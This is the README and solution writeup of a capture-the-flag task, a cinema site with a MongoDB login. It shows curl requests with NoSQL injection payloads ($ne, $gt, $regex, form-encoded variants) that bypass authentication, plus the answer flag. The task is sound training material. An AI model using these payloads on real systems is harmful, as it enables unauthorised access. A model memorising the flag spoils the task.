# Название таски Кинотеатр «Ночной сеанс» — NoSQL injection (лёгкая)

Подпольный онлайн-кинотеатр. Вход только для сотрудников.

## Запуск

```bash
docker compose up --build
# приложение: http://localhost:3000
```

## Задание

Обойти логин и получить флаг. Известно: бэкенд кладёт тело JSON-запроса
напрямую в фильтр MongoDB (`findOne`), без очистки.

## Подсказка в коде

В исходнике страницы (`Ctrl+U`) остался HTML-комментарий с внутренним API:

```http
POST /login
Content-Type: application/json

{"username":"<логин>","password":"<пароль>"}
```

## Решение (writeup)

1. Проверяем, что неверные данные не пускают:

```bash
curl -s -X POST http://localhost:3000/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"test","password":"test"}'
```

Ответ:

```json
{"ok":false,"error":"Неверный логин или пароль"}
```

2. Вместо строк подставляем операторы MongoDB `$ne` (*not equal*):

```bash
curl -s -X POST http://localhost:3000/login \
  -H 'Content-Type: application/json' \
  -d '{"username":{"$ne":null},"password":{"$ne":null}}'
```

3. Сервер выполняет:

```js
User.findOne({ username: { $ne: null }, password: { $ne: null } })
```

Этот фильтр возвращает **первого** пользователя, у которого логин и пароль
не равны `null`. Админ `Roma` добавлен первым, поэтому ответ содержит флаг:

```json
{"ok":true,"message":"Добро пожаловать, Roma!","flag":"RCPISS{n0sq1_1nj3ct10n_3asy}"}
```

## Альтернативные payload'ы

Операторы сравнения:

```bash
curl -s -X POST http://localhost:3000/login \
  -H 'Content-Type: application/json' \
  -d '{"username":{"$gt":""},"password":{"$gt":""}}'
```

Регэксп:

```bash
curl -s -X POST http://localhost:3000/login \
  -H 'Content-Type: application/json' \
  -d '{"username":{"$regex":".*"},"password":{"$regex":".*"}}'
```

Form-urlencoded-вариант (без смены `Content-Type` на JSON):

```bash
curl -s -X POST http://localhost:3000/login \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username[$ne]=x&password[$ne]=x'
```

Сервер парсит вложенные поля через `express.urlencoded({ extended: true })`,
поэтому получается `{"username": {"$ne": "x"}, "password": {"$ne": "x"}}`.

> В PowerShell одиночные кавычки работают так же, но `$ne` внутри двойных
> кавычек раскроется как переменная — используйте одинарные или экранируйте.

## Флаг

`RCPISS{n0sq1_1nj3ct10n_3asy}`